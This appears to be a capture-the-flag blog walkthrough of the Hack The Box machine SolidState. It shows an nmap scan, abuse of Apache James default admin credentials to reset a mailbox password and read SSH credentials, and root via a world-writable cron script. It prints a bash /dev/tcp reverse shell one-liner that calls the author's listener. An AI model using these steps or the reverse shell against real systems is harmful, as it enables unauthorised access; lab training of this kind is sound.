---
title: "Hackthebox SolidState Walkthrough"
description: "Hackthebox SolidState Walkthrough"
date: 2026-11-28 10:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,SolidState,Walkthrough,Linux]
image :
    path : /assets/img/solidstate/banner.png
---

- SolidState is a Linux Medium Level Machine running the Apache James mail server . we abuse the James remote administration tool with its default credentials to reset a user's mailbox password , read their mail for ssh credentials , break out of a restricted rbash shell , and finally ride a world writable root cron script to root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- kicking off with nmap .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/SolidState]
└─$ nmap -sC -sV -p- 10.129.9.222 --min-rate=5000 -oN ss.nmap 
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.4p1 Debian 10+deb9u1 (protocol 2.0)
25/tcp   open  smtp?
80/tcp   open  http    Apache httpd 2.4.25 ((Debian))
110/tcp  open  pop3?
119/tcp  open  nntp?
4555/tcp open  rsip?
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

- a mail stack : smtp , pop3 , nntp , and an odd service on 4555 . connecting to the pop3 banner revealed this is the Apache James 2.3.2 server , and 4555 is its remote administration port .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/SolidState]
└─$ telnet solidstate.htb 110
+OK solidstate POP3 server (JAMES POP3 Server 2.3.2) ready 
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the James remote admin tool on 4555 still uses its default root:root credentials , and once logged in i could list the mailbox accounts and reset any of their passwords .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/SolidState]
└─$ telnet 10.129.9.222 4555
JAMES Remote Administration Tool 2.3.2
Login id:
root
Password:
root
Welcome root. HELP for a list of commands
listusers
Existing accounts 6
user: james
user: thomas
user: john
user: mindy
user: mailadmin
```

- so i reset mindy's mailbox password , then logged into pop3 as mindy and read her mail . one of the messages contained her ssh credentials .

```
setpassword mindy Nothing8$
Password for mindy reset
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/SolidState]
└─$ telnet 10.129.9.222 110
USER mindy
PASS Nothing8$
+OK Welcome mindy
retr 2
Here are your ssh credentials to access the system. 
username: mindy
pass: P@55W0rd1!2@
```

- logging in over ssh as mindy dropped me into a restricted rbash shell with a very limited PATH . i broke out of it by requesting a non interactive command / shell on the ssh connection , and from there i could read the user flag .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/SolidState]
└─$ ssh mindy@10.129.9.222
${debian_chroot:+($debian_chroot)}mindy@solidstate:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- i uploaded linpeas and ran it , and the standout finding was in /opt . there is a tmp.py script owned by root but set world writable ( rwxrwxrwx ) , which strongly suggests root is executing it on a schedule .

```
╔══════════╣ Unexpected in /opt (usually empty)
drwxr-xr-x 11 root root 4096 Apr 26  2021 james-2.3.2
-rwxrwxrwx  1 root root  105 Aug 22  2017 tmp.py
```

- since i can write to that script and root runs it , i simply replaced its contents with a python reverse shell one liner and waited for the cron to pick it up .

```
bash -c 'bash -i >& /dev/tcp/10.10.14.69/4343 0>&1'
```

- my listener caught the callback as root , and both flags were mine .

```
root@solidstate:~# cat /home/mindy/user.txt
root@solidstate:~# cat /root/root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
